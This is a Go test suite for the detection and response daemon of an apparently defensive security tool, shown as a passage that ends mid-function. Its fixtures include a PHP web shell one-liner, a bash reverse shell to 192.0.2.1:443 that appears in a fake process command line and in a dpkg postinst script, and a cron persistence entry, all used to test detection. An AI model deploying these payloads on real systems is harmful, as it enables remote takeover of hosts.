package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/s-b-repo/cau/internal/canary"
	"github.com/s-b-repo/cau/internal/correlate"
	"github.com/s-b-repo/cau/internal/quarantine"
	"github.com/s-b-repo/cau/internal/selftest"
	"github.com/s-b-repo/cau/internal/watch"
	"github.com/s-b-repo/cau/scanner"
)

// inert text with the shape the file layer flags. It never runs: the fixture
// process is `sleep`, whose /proc entry merely points here.
const fixtureShell = "<?php system($_GET['c']); ?>\n"

const tcpTable = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" +
	"   0: 0100007F:A0B4 0200A8C0:115C 01 00000000:00000000 00:00000000 00000000  1000        0 777 1 0000 20 4\n"

type fixture struct {
	dir, proc, root, store string
	out                    bytes.Buffer
	d                      *defender
}

func newFixture(t *testing.T) *fixture {
	t.Helper()
	f := &fixture{dir: t.TempDir()}
	f.proc, f.root, f.store = filepath.Join(f.dir, "proc"), filepath.Join(f.dir, "root"), filepath.Join(f.dir, "vault")
	for _, d := range []string{f.proc, filepath.Join(f.root, "etc")} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	f.d = &defender{
		engine:   &scanner.Engine{Tradecraft: true, Heuristics: true},
		procRoot: f.proc, persistRoot: f.root, hostRoot: f.root, process: true, persistence: true,
		store: f.store, json: true, out: &f.out, warn: func(string, ...interface{}) {},
	}
	f.d.ready()
	return f
}

// child starts a real process the response can reach. The scanner only ever sees
// the fixture /proc, so nothing else on the machine can be signalled.
func child(t *testing.T) *exec.Cmd {
	t.Helper()
	c := exec.Command("sleep", "60")
	if err := c.Start(); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = c.Process.Kill(); _ = c.Wait() })
	return c
}

func (f *fixture) addProc(t *testing.T, pid int, comm, exe, cmdline, fd string) {
	t.Helper()
	base := filepath.Join(f.proc, strconv.Itoa(pid))
	for _, d := range []string{"fd", "net"} {
		if err := os.MkdirAll(filepath.Join(base, d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	for name, body := range map[string]string{"comm": comm + "\n", "cmdline": cmdline + "\x00", "status": "PPid:\t1\n", "net/tcp": tcpTable} {
		if err := os.WriteFile(filepath.Join(base, name), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	writeDefendProcStat(t, base, pid, comm, 1000)
	_ = os.Symlink(exe, filepath.Join(base, "exe"))
	if fd != "" {
		_ = os.Symlink(fd, filepath.Join(base, "fd", "0"))
		_ = os.Symlink(fd, filepath.Join(base, "fd", "1"))
	}
}

func writeDefendProcStat(t *testing.T, dir string, pid int, comm string, startTicks uint64) {
	t.Helper()
	stat := fmt.Sprintf("%d (%s) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 %d 0 0\n", pid, comm, startTicks)
	if err := os.WriteFile(filepath.Join(dir, "stat"), []byte(stat), 0o644); err != nil {
		t.Fatal(err)
	}
}

func (f *fixture) implant(t *testing.T) string {
	t.Helper()
	p := filepath.Join(f.dir, "implant")
	if err := os.WriteFile(p, []byte(fixtureShell), 0o755); err != nil {
		t.Fatal(err)
	}
	return p
}

func (f *fixture) cron(t *testing.T, target string) {
	t.Helper()
	d := filepath.Join(f.root, "etc", "cron.d")
	_ = os.MkdirAll(d, 0o755)
	if err := os.WriteFile(filepath.Join(d, "job"), []byte("* * * * * root /var/tmp/x "+target+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
}

func state(t *testing.T, pid int) string {
	t.Helper()
	b, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", pid))
	if err != nil {
		t.Fatal(err)
	}
	return strings.Fields(string(b[strings.LastIndexByte(string(b), ')')+1:]))[0]
}

func hasLayer(inc correlate.Incident, l correlate.Layer) bool {
	for _, x := range inc.Layers {
		if x == l {
			return true
		}
	}
	return false
}

// The whole chain: a live shell, the file it runs, and the entry that restarts
// it are one incident, and the response reaches both.
func TestDefendChainsLayersAndResponds(t *testing.T) {
	f := newFixture(t)
	c := child(t)
	impl := f.implant(t)
	f.addProc(t, c.Process.Pid, "bash", impl, "bash", "socket:[777]")
	f.cron(t, impl)
	f.d.action, f.d.quarantine = "stop", true

	got := f.d.cycle()
	if len(got) != 1 {
		t.Fatalf("one artefact must be one incident, got %d: %s", len(got), f.out.String())
	}
	inc := got[0]
	for _, l := range []correlate.Layer{correlate.LayerProcess, correlate.LayerFile, correlate.LayerPersistence} {
		if !hasLayer(inc, l) {
			t.Errorf("missing layer %s: %+v", l, inc.Layers)
		}
	}
	if !inc.Confirmed {
		t.Fatalf("not confirmed: %+v", inc)
	}
	deadline := time.Now().Add(2 * time.Second)
	for state(t, c.Process.Pid) != "T" && time.Now().Before(deadline) {
		time.Sleep(10 * time.Millisecond)
	}
	if s := state(t, c.Process.Pid); s != "T" {
		t.Fatalf("process not stopped: state %s\n%s", s, f.out.String())
	}
	if _, err := os.Stat(impl); !os.IsNotExist(err) {
		t.Fatalf("the implant should be in the vault: %v\n%s", err, f.out.String())
	}
	s, err := quarantine.Open(f.store)
	if err != nil {
		t.Fatal(err)
	}
	if entries, _ := s.List(); len(entries) != 1 {
		t.Fatalf("vault holds %d entries", len(entries))
	}
	if _, err := os.Stat(filepath.Join(f.root, "etc", "cron.d", "job")); err != nil {
		t.Fatalf("the cron table must never be touched: %v", err)
	}
}

// The rule the whole response stands on: argv text alone never acts, whatever
// the flags say. This is what keeps `grep "/dev/tcp" notes` safe.
func TestDefendArgvAloneAlertsOnly(t *testing.T) {
	f := newFixture(t)
	c := child(t)
	f.addProc(t, c.Process.Pid, "bash", "/usr/bin/bash", "bash -i >& /dev/tcp/192.0.2.1/443 0>&1", "")
	f.d.action = "kill"

	got := f.d.cycle()
	if len(got) != 1 || got[0].Confirmed {
		t.Fatalf("must alert, not confirm: %+v", got)
	}
	if strings.Contains(f.out.String(), `"actions"`) {
		t.Fatalf("an unconfirmed incident must record no action: %s", f.out.String())
	}
	// A signal lands asynchronously, so reading the state at once proves nothing.
	time.Sleep(200 * time.Millisecond)
	if s := state(t, c.Process.Pid); s == "T" || s == "Z" {
		t.Fatalf("an unconfirmed process was signalled: state %s", s)
	}
}

// A system executable must never become the thing that is quarantined.
func TestDefendNeverQuarantinesSystemBinary(t *testing.T) {
	f := newFixture(t)
	c := child(t)
	f.addProc(t, c.Process.Pid, "bash", "/usr/bin/bash", "bash", "socket:[777]")
	f.d.action, f.d.quarantine = "stop", true
	got := f.d.cycle()
	if len(got) != 1 || !got[0].Confirmed {
		t.Fatalf("got %+v", got)
	}
	if strings.Contains(f.out.String(), "quarantined") {
		t.Fatalf("a system path was quarantined: %s", f.out.String())
	}
}

// A file dropped now and run later must still join, or waiting beats the chain.
func TestDefendJoinsAcrossTime(t *testing.T) {
	f := newFixture(t)
	impl := f.implant(t)
	f.d.enqueue(impl)
	first := f.d.cycle()
	if len(first) != 1 || first[0].Confirmed {
		t.Fatalf("a lone heuristic file alerts: %+v", first)
	}
	c := child(t)
	f.addProc(t, c.Process.Pid, "sshd", impl, "sshd", "")
	second := f.d.cycle()
	if len(second) != 1 || !second[0].Confirmed || !hasLayer(second[0], correlate.LayerFile) || !hasLayer(second[0], correlate.LayerProcess) {
		t.Fatalf("the later process must join the earlier file: %+v", second)
	}
}

func TestDefendReportsOnceUntilEvidenceChanges(t *testing.T) {
	f := newFixture(t)
	f.d.enqueue(f.implant(t))
	if got := f.d.cycle(); len(got) != 1 {
		t.Fatalf("got %+v", got)
	}
	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("the same evidence must not re-alert every cycle: %+v", got)
	}
}

func TestDefendCleanFileDropsOutWhenRewritten(t *testing.T) {
	f := newFixture(t)
	p := f.implant(t)
	f.d.enqueue(p)
	f.d.cycle()
	if err := os.WriteFile(p, []byte("nothing to see\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.d.enqueue(p)
	f.d.cycle()
	if e := f.d.files[p]; e.hit {
		t.Fatalf("a cleaned file must stop being evidence: %+v", e)
	}
}

func TestDefendKernelRefusalIsReported(t *testing.T) {
	f := newFixture(t)
	log := filepath.Join(f.dir, "kernel.jsonl")
	line := `{"pid":4242,"tgid":4242,"uid":33,"reason":"netshell","denied":true,"peer":"192.0.2.1:443","comm":"php","exe":"sh"}` + "\n"
	if err := os.WriteFile(log, []byte(line), 0o600); err != nil {
		t.Fatal(err)
	}
	f.d.kernelEvents = log
	got := f.d.cycle()
	if len(got) != 1 || !got[0].Confirmed || !hasLayer(got[0], correlate.LayerKernel) {
		t.Fatalf("got %+v", got)
	}
	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("an old log line is not news: %+v", got)
	}
}

func TestDefendCanaryIsLive(t *testing.T) {
	f := newFixture(t)
	m, err := canary.Plant(filepath.Join(f.dir, "decoys"), 1)
	if err != nil {
		t.Fatal(err)
	}
	manifest := filepath.Join(f.dir, "canary.json")
	if err := canary.WriteManifest(manifest, m); err != nil {
		t.Fatal(err)
	}
	f.d.canaryManifest = manifest
	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("an intact canary is silent: %+v", got)
	}
	if err := os.WriteFile(m.Canaries[0].Path, []byte("encrypted"), 0o600); err != nil {
		t.Fatal(err)
	}
	got := f.d.cycle()
	if len(got) != 1 || !got[0].Confirmed || !hasLayer(got[0], correlate.LayerCanary) {
		t.Fatalf("a rewritten decoy must confirm: %+v", got)
	}
}

func TestDefendPackageLayer(t *testing.T) {
	f := newFixture(t)
	info := filepath.Join(f.dir, "dpkg")
	_ = os.MkdirAll(info, 0o755)
	body := "#!/bin/sh\nbash -i >& /dev/tcp/192.0.2.1/443 0>&1\n"
	if err := os.WriteFile(filepath.Join(info, "evil.postinst"), []byte(body), 0o755); err != nil {
		t.Fatal(err)
	}
	f.d.dpkgInfo, f.d.packageInterval = info, time.Hour
	got := f.d.cycle()
	if len(got) != 1 || got[0].Confirmed || !hasLayer(got[0], correlate.LayerPackage) {
		t.Fatalf("a package finding alerts alone: %+v", got)
	}
	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("the audit keeps its own slower pace: %+v", got)
	}
}

// End to end through the real watcher: a file appears and an alert follows,
// with no scheduled cycle to help it.
func TestDefendRealTimeWatch(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	drop := t.TempDir()
	f.d.roots = []string{drop}
	w, err := watch.New(f.d.roots, 0)
	if err != nil {
		t.Skipf("inotify unavailable: %v", err)
	}
	defer w.Close()
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() { f.d.run(w, time.Hour, stop, func(string, ...interface{}) {}); close(done) }()
	defer func() { close(stop); <-done }()

	time.Sleep(100 * time.Millisecond)
	if err := os.WriteFile(filepath.Join(drop, "shell.php"), []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		f.d.mu.Lock()
		seen := len(f.d.seen)
		f.d.mu.Unlock()
		if seen > 0 {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	t.Fatal("no incident from a dropped file")
}

// A watched root deleted and recreated has no watched parent to announce its
// return: the sweep re-arms it, the file that landed while nothing was watching
// is scanned, and the next file after that is a live event again.
func TestDefendHealsAWatchedRootThatCameBack(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	drop := t.TempDir()
	f.d.roots = []string{drop}
	w, err := watch.New(f.d.roots, 0)
	if err != nil {
		t.Skipf("inotify unavailable: %v", err)
	}
	defer w.Close()
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() { f.d.run(w, time.Hour, stop, func(string, ...interface{}) {}); close(done) }()
	defer func() { close(stop); <-done }()

	if err := os.RemoveAll(drop); err != nil {
		t.Fatal(err)
	}
	// Wait for the kernel to take the watch away before bringing the root back.
	deadline := time.Now().Add(5 * time.Second)
	for w.Lost() == 0 && time.Now().Before(deadline) {
		time.Sleep(10 * time.Millisecond)
	}
	if w.Lost() == 0 {
		t.Fatal("the watcher never lost the deleted root")
	}
	if err := os.MkdirAll(drop, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(drop, "shell.php"), []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}

	// hits is keyed by path, so it counts scans rather than raised incidents
	// (two files with the same shape raise the same incident once).
	scanned := func() int {
		f.d.mu.Lock()
		defer f.d.mu.Unlock()
		return len(f.d.hits)
	}
	// The heal rides the sweep: request one, the way a lost-events warning would.
	f.d.requestSweep()
	deadline = time.Now().Add(5 * time.Second)
	for scanned() == 0 && time.Now().Before(deadline) {
		time.Sleep(20 * time.Millisecond)
	}
	if scanned() == 0 {
		t.Fatal("the file that landed while nothing was watching was never scanned")
	}
	// Wait for the watch itself to come back before writing the second file:
	// the sweep may scan the first one before the heal finishes re-walking.
	deadline = time.Now().Add(5 * time.Second)
	for w.Dirs() != 1 && time.Now().Before(deadline) {
		time.Sleep(20 * time.Millisecond)
	}
	if w.Dirs() != 1 {
		t.Fatal("the sweep never re-armed the deleted root's watch")
	}
	// The decisive half: with the watch re-armed the next file is an event,
	// not a sweep finding — the next sweep is an hour away. Snapshot the scan
	// count BEFORE writing so a fast worker cannot finish before the baseline
	// read.
	before := scanned()
	if err := os.WriteFile(filepath.Join(drop, "after.php"), []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}
	// Fifteen seconds, not five: this chain is watch event → queue → worker →
	// scan → publish, and the suite runs it under load, where five seconds was
	// measured to be too tight — a slow pass is not a silent root.
	deadline = time.Now().Add(15 * time.Second)
	for scanned() == before && time.Now().Before(deadline) {
		time.Sleep(20 * time.Millisecond)
	}
	if scanned() == before {
		t.Fatal("a file written after the heal was not seen in real time: the root is still unwatched")
	}
}

// A new file in a drop zone must not wait for every layer, but a change to what
// runs at boot must reach the persistence audit at once.
func TestDefendChangeRouting(t *testing.T) {
	f := newFixture(t)
	woken := func() bool {
		select {
		case <-f.d.wakePersistence:
			return true
		default:
			return false
		}
	}
	f.d.enqueue("/tmp/new-file")
	if woken() {
		t.Fatal("a drop-zone file only needs the file layer")
	}
	f.d.enqueue("/etc/cron.d/new-job")
	if !woken() {
		t.Fatal("a persistence change needs the audit now")
	}
	if woken() {
		t.Fatal("the request is consumed by the pass it asked for")
	}
}

// The file path correlates with what the other layers last published.
func TestFileJoinsLastPublishedView(t *testing.T) {
	f := newFixture(t)
	f.d.persistence = false
	impl := f.implant(t)
	f.d.publish(viewPersistence, []correlate.Signal{{Layer: correlate.LayerPersistence, Class: "persist.cron.x", Score: 8, Files: []string{"/etc/cron.d/j", impl}}})
	f.d.enqueue(impl)
	got := f.d.cycle()
	if len(got) != 1 || !got[0].Confirmed {
		t.Fatalf("got %+v", got)
	}
}

func TestDefendVaultIsNotRescanned(t *testing.T) {
	f := newFixture(t)
	f.d.enqueue(filepath.Join(f.store, "blobs", "x"))
	if f.d.queue.size() != 0 {
		t.Fatal("the vault's own writes must not be treated as new files")
	}
}

func TestDefendFlags(t *testing.T) {
	for _, args := range [][]string{{"--format", "xml"}, {"--respond", "nuke"}, {"--interval", "0s"}} {
		var o, e bytes.Buffer
		if code := cmdDefend(args, &o, &e); code != 4 {
			t.Errorf("%v: exit %d, want usage", args, code)
		}
	}
}

// The word `none` is offered in --help's own text for --respond, so it is the
// spelling an operator types first — and it was the only one the check rejected.
// The two spellings that did work were the empty string and a bare `=`, which
// nobody reaches for. A switch that turns confirmation off is one an operator
// reaches for under pressure, so a hidden alias there is the worst place for
// one. `--respond none` and `--respond=` are the same switch and both must parse.
func TestRespondNoneIsTheSameSwitchAsEmpty(t *testing.T) {
	// --interval is validated AFTER --respond, so passing --interval -1s proves
	// --respond itself passed validation rather than failing earlier on --format.
	for _, spelling := range []string{"none", "  NONE  ", "", "stop ", "KILL"} {
		var o, e bytes.Buffer
		if code := cmdDefend([]string{"--respond", spelling, "--interval", "-1s"}, &o, &e); code != 4 {
			t.Errorf("--respond %q: exit %d, want usage", spelling, code)
		} else if !strings.Contains(e.String(), "--interval must be positive") {
			t.Errorf("--respond %q did not reach --interval check: %s", spelling, e.String())
		}
	}

	// A genuinely invalid action is rejected at the --respond check.
	var o, e bytes.Buffer
	if code := cmdDefend([]string{"--respond", "nuke", "--interval", "-1s"}, &o, &e); code != 4 {
		t.Errorf("--respond nuke: exit %d, want usage", code)
	} else if !strings.Contains(e.String(), "must be stop, kill or none") {
		t.Errorf("--respond nuke: want respond validation error, got %q", e.String())
	}

	// applyReportOnly normalises uppercase/padded "NONE" to "".
	r := "  NONE  "
	q, b, n := true, true, true
	applyReportOnly(false, &r, &q, &b, &n)
	if r != "" {
		t.Errorf("applyReportOnly did not normalize NONE to empty string: got %q", r)
	}
}

// report-only collapses respond to "", and the respond check is written as
// "anything but empty". So on a host that has watched for a while — report-only
// is exactly what such a host's cau.conf carries — an invalid --respond used to
// be accepted and the daemon started, instead of failing with usage. TestDefendFlags
// only catches this because this host's /etc/cau/cau.conf happens to set
// report-only; a config file makes it deterministic everywhere.
func TestRespondIsRejectedEvenWhenReportOnlyHidesIt(t *testing.T) {
	conf := filepath.Join(t.TempDir(), "cau.conf")
	if err := os.WriteFile(conf, []byte("report-only = true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var o, e bytes.Buffer
	if code := cmdDefend([]string{"--config", conf, "--respond", "nuke"}, &o, &e); code != 4 {
		t.Fatalf("exit %d, want usage: an invalid --respond must be rejected whatever report-only says", code)
	}
	if want := "--respond must be stop, kill or none"; !strings.Contains(e.String(), want) {
		t.Errorf("want the respond diagnosis %q, got %q", want, e.String())
	}

	// The same check must still be reached with a valid respond, not skipped. A
	// valid --respond starts the daemon rather than returning, so it cannot be
	// asserted directly here; pairing it with a second invalid flag reaches the
	// same validation path without starting anything.
	o.Reset()
	e.Reset()
	if code := cmdDefend([]string{"--config", conf, "--respond", "kill", "--format", "xml"}, &o, &e); code != 4 {
		t.Fatalf("exit %d, want usage: --format xml is invalid on the same path", code)
	}
	if want := "--format must be text or json"; !strings.Contains(e.String(), want) {
		t.Errorf("want the format diagnosis %q, got %q", want, e.String())
	}
}

func TestDefendJSONIsOneObjectPerLine(t *testing.T) {
	f := newFixture(t)
	f.d.enqueue(f.implant(t))
	f.d.cycle()
	for _, line := range strings.Split(strings.TrimSpace(f.out.String()), "\n") {
		var v map[string]any
		if err := json.Unmarshal([]byte(line), &v); err != nil || v["incident"] == nil {
			t.Fatalf("not an alert line: %q (%v)", line, err)
		}
	}
}

// startDaemon runs the real daemon loop over the fixture and stops it at the end
// of the test, which also proves shutdown never hangs.
func (f *fixture) startDaemon(t *testing.T, roots ...string) *syncWriter {
	t.Helper()
	out := &syncWriter{}
	f.d.out = out
	f.d.roots = roots
	w, err := watch.New(roots, 0)
	if err != nil {
		t.Skipf("inotify unavailable: %v", err)
	}
	stop, done := make(chan struct{}), make(chan struct{})
	go func() { f.d.run(w, time.Hour, stop, func(string, ...interface{}) {}); close(done) }()
	t.Cleanup(func() {
		close(stop)
		select {
		case <-done:
		case <-time.After(30 * time.Second):
			t.Error("the daemon did not shut down")
		}
		_ = w.Close()
	})
	return out
}

type syncWriter struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (w *syncWriter) Write(p []byte) (int, error) {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.b.Write(p)
}

func (w *syncWriter) String() string {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.b.String()
}

func (w *syncWriter) incidents(t *testing.T) []correlate.Incident {
	t.Helper()
	var out []correlate.Incident
	for _, line := range strings.Split(strings.TrimSpace(w.String()), "\n") {
		var v struct{ Incident correlate.Incident }
		if line != "" && json.Unmarshal([]byte(line), &v) == nil {
			out = append(out, v.Incident)
		}
	}
	return out
}

func waitFor(t *testing.T, what string, ok func() bool) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for !ok() {
		if time.Now().After(deadline) {
			t.Fatalf("timed out waiting for %s", what)
		}
		time.Sleep(2 * time.Millisecond)
	}
}

// The regression this design exists for. A layer stuck in the middle of a pass,
// as the package audit used to be for ten seconds at a time, must delay nothing
// but itself: the dropped file still has to alert while it hangs.
func TestStuckLayerDoesNotHoldADroppedFile(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	f.d.canaryManifest = filepath.Join(f.dir, "no-such-manifest")
	release := make(chan struct{})
	var stuck atomic.Bool
	f.d.warn = func(string, ...interface{}) {
		stuck.Store(true)
		<-release
	}
	drop := t.TempDir()
	out := f.startDaemon(t, drop)
	t.Cleanup(func() { close(release) }) // runs before startDaemon's cleanup
	waitFor(t, "the layer to be stuck", stuck.Load)

	if err := os.WriteFile(filepath.Join(drop, "shell.php"), []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "the alert", func() bool { return len(out.incidents(t)) == 1 })
}

// The scenario end to end through the real watcher and audit: a dropped file
// alerts, the entry that runs it arrives afterwards, and that confirms it with no
// scheduled pass to help.
func TestDroppedFileThenPersistenceEntryConfirms(t *testing.T) {
	f := newFixture(t)
	f.d.process = false
	drop := t.TempDir()
	cron := filepath.Join(f.root, "etc", "cron.d")
	if err := os.MkdirAll(cron, 0o755); err != nil {
		t.Fatal(err)
	}
	zones := dropZones
	dropZones = []string{drop + "/"} // the fixture lives under /tmp, itself a drop zone
	t.Cleanup(func() { dropZones = zones })
	out := f.startDaemon(t, drop, cron)
	time.Sleep(100 * time.Millisecond) // let the first passes finish, with nothing to see

	impl := filepath.Join(drop, "shell.php")
	if err := os.WriteFile(impl, []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "the alert", func() bool { return len(out.incidents(t)) == 1 })
	if inc := out.incidents(t)[0]; inc.Confirmed {
		t.Fatalf("one layer must only alert: %+v", inc)
	}
	if err := os.WriteFile(filepath.Join(cron, "job"), []byte("* * * * * root /var/tmp/x "+impl+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "confirmation", func() bool {
		for _, inc := range out.incidents(t) {
			if inc.Confirmed && hasLayer(inc, correlate.LayerFile) && hasLayer(inc, correlate.LayerPersistence) {
				return true
			}
		}
		return false
	})
}

// A persistence entry no watch covers would otherwise wait for the next interval
// to join: a new hit asks the other layers now.
func TestNewHitWakesTheOtherLayers(t *testing.T) {
	f := newFixture(t)
	impl := f.implant(t)
	f.d.scanFile(impl, impl)
	select {
	case <-f.d.wakePersistence:
	default:
		t.Fatal("a new hit must wake the persistence audit")
	}
	if err := os.WriteFile(impl, []byte(fixtureShell+"# changed\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.d.scanFile(impl, impl)
	select {
	case <-f.d.wakePersistence:
		t.Fatal("a file already flagged must not keep waking the audit, or a noisy one spins it")
	default:
	}
}

func TestManyDropsRaiseOneIncidentEach(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	drop := t.TempDir()
	out := f.startDaemon(t, drop)
	time.Sleep(50 * time.Millisecond)
	const n = 200
	for i := range n {
		if err := os.WriteFile(filepath.Join(drop, fmt.Sprintf("s%d.php", i)), []byte(fixtureShell), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	waitFor(t, "every alert", func() bool { return len(out.incidents(t)) >= n })
	if got := out.incidents(t); len(got) != n {
		t.Fatalf("%d incidents from %d files", len(got), n)
	}
}

// Text output is several lines per incident, so concurrent ones must not mix.
func TestConcurrentIncidentsNeverInterleave(t *testing.T) {
	f := newFixture(t)
	f.d.json = false
	var wg sync.WaitGroup
	for i := range 50 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			f.d.emit(correlate.Incident{ID: fmt.Sprintf("id%d", i), Why: "why", Files: []string{"/a", "/b"}}, nil)
		}()
	}
	wg.Wait()
	blocks := strings.Split(f.out.String(), "\n [!] ")
	if len(blocks) != 51 {
		t.Fatalf("%d blocks", len(blocks))
	}
	for _, b := range blocks[1:] {
		if !strings.HasPrefix(b, "ALERT incident id") || strings.Count(b, "file   :") != 2 {
			t.Fatalf("mixed output: %q", b)
		}
	}
}

// Two incidents can name one file while the first is still moving it. The file is
// large and the responders are released together so that, without the lock, they
// really do overlap: every one of them gets past the check that the file exists
// long before the first has finished reading it into the vault.
func TestConcurrentResponsesQuarantineOnce(t *testing.T) {
	f := newFixture(t)
	f.d.quarantine = true
	impl := filepath.Join(f.dir, "large-implant")
	if err := os.WriteFile(impl, make([]byte, 16<<20), 0o755); err != nil {
		t.Fatal(err)
	}
	// Flagged directly: only a flagged file moves, and scanning 16 MiB of a real
	// fixture would hide the overlap this test is here to force.
	sig := correlate.Signal{Layer: correlate.LayerFile, Class: "file.suspicious", Score: 8, Files: []string{impl}}
	f.d.scanFile(impl, impl)
	e := f.d.files[impl]
	e.hit, e.signal, e.racy = true, sig, false
	f.d.files[impl], f.d.hits[impl] = e, sig
	inc := correlate.Incident{ID: "x", Confirmed: true, Signals: []correlate.Signal{sig}}
	var wg sync.WaitGroup
	var moved atomic.Int32
	gate := make(chan struct{})
	for range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			<-gate
			for _, a := range f.d.respond(inc, nil) {
				if strings.HasPrefix(a, "quarantined") {
					moved.Add(1)
				}
			}
		}()
	}
	close(gate)
	wg.Wait()
	if moved.Load() != 1 {
		t.Fatalf("quarantined %d times", moved.Load())
	}
	s, err := quarantine.Open(f.store)
	if err != nil {
		t.Fatal(err)
	}
	if entries, _ := s.List(); len(entries) != 1 {
		t.Fatalf("vault holds %d entries", len(entries))
	}
}

// A detector crashing on a file is news whether or not the retry worked, and it
// must reach the operator as an alert.
func TestDetectorPanicAlerts(t *testing.T) {
	for _, recovered := range []bool{true, false} {
		r := scanner.ScanResult{Verdict: scanner.VerdictClean, Panics: []scanner.DetectorPanic{{Detector: "pdf", Value: "index out of range", Attempts: 2, Recovered: recovered}}}
		if !recovered {
			r.Verdict = scanner.VerdictError
		}
		sig, hit := fileSignal("/srv/report.pdf", r, nil)
		if !hit || sig.Class != "file.detector-panic" || !strings.Contains(sig.Detail, "pdf") {
			t.Fatalf("recovered=%v: not raised: %+v", recovered, sig)
		}
	}
}

// The other half of that rule. A parser bug can be tripped by a harmless file, so
// a crash alone must never move a file or stop a process.
func TestDetectorPanicAloneNeverActs(t *testing.T) {
	r := scanner.ScanResult{Verdict: scanner.VerdictError, Panics: []scanner.DetectorPanic{{Detector: "pdf", Value: "boom", Attempts: 2}}}
	sig, _ := fileSignal("/srv/report.pdf", r, nil)
	got := correlate.Build([]correlate.Signal{sig})
	if len(got) != 1 || got[0].Confirmed {
		t.Fatalf("a crash must only alert: %+v", got)
	}
	if p := correlate.PlanFor(got[0]); len(p.Quarantine) != 0 || len(p.Stop) != 0 {
		t.Fatalf("a crash planned a response: %+v", p)
	}
}

func TestDetectorPanicKeepsTheStrongerVerdict(t *testing.T) {
	r := scanner.ScanResult{Verdict: scanner.VerdictMalicious, ThreatName: "x", Detected: true,
		Panics: []scanner.DetectorPanic{{Detector: "pdf", Value: "boom", Attempts: 2}}}
	sig, hit := fileSignal("/srv/x", r, nil)
	if !hit || sig.Class != "file.malicious" || !sig.Definitive || !strings.Contains(sig.Detail, "pdf") {
		t.Fatalf("got %+v", sig)
	}
}

// A task that panics gets its retry at once, the operator hears about it on the
// incident stream, and the rest of the daemon keeps working throughout.
func TestCrashedTaskRetriesAndAlerts(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	f.d.canaryManifest = filepath.Join(f.dir, "no-such-manifest")
	var calls atomic.Int32
	f.d.warn = func(string, ...interface{}) {
		if calls.Add(1) == 1 {
			panic("the canary layer fell over")
		}
	}
	drop := t.TempDir()
	out := f.startDaemon(t, drop)
	waitFor(t, "the crash alert", func() bool { return strings.Contains(out.String(), "defend.crash.canary") })
	waitFor(t, "the retry", func() bool { return calls.Load() >= 2 })

	inc := out.incidents(t)[0]
	if inc.Confirmed || !hasLayer(inc, correlate.LayerSelf) {
		t.Fatalf("a crash is an alert about the agent: %+v", inc)
	}
	if err := os.WriteFile(filepath.Join(drop, "shell.php"), []byte(fixtureShell), 0o644); err != nil {
		t.Fatal(err)
	}
	waitFor(t, "a file alert after the crash", func() bool { return len(out.incidents(t)) >= 2 })
}

// A panic that repeats must not spin the daemon or repeat the alert.
func TestRepeatingCrashIsBoundedAndAlertsOnce(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	f.d.canaryManifest = filepath.Join(f.dir, "no-such-manifest")
	var calls atomic.Int32
	f.d.warn = func(string, ...interface{}) {
		calls.Add(1)
		panic("always")
	}
	out := f.startDaemon(t, t.TempDir())
	waitFor(t, "the crash alert", func() bool { return strings.Contains(out.String(), "defend.crash.canary") })
	time.Sleep(100 * time.Millisecond)
	if n := calls.Load(); n != defendAttempts {
		t.Fatalf("%d attempts, want %d until the next trigger", n, defendAttempts)
	}
	if n := strings.Count(out.String(), "defend.crash.canary\""); n != 1 {
		t.Fatalf("raised %d times", n)
	}
}

// A retried join must not have lost the events the crashed one was holding.
func TestOnceOnlyEvidenceSurvivesAFailedJoin(t *testing.T) {
	f := newFixture(t)
	refusal := correlate.Signal{Layer: correlate.LayerKernel, Class: "kernel.refused.netshell", Score: 9, PID: 42, Live: true}
	f.d.events = []correlate.Signal{refusal}
	bad := correlate.Signal{Layer: correlate.LayerFile, Files: []string{"/srv/x"}}
	f.d.hits["/srv/x"] = bad
	if fresh, _ := f.d.join(); len(fresh) != 2 {
		t.Fatalf("got %+v", fresh)
	}
	if len(f.d.events) != 0 {
		t.Fatal("events are once-only: a join that finished must consume them")
	}
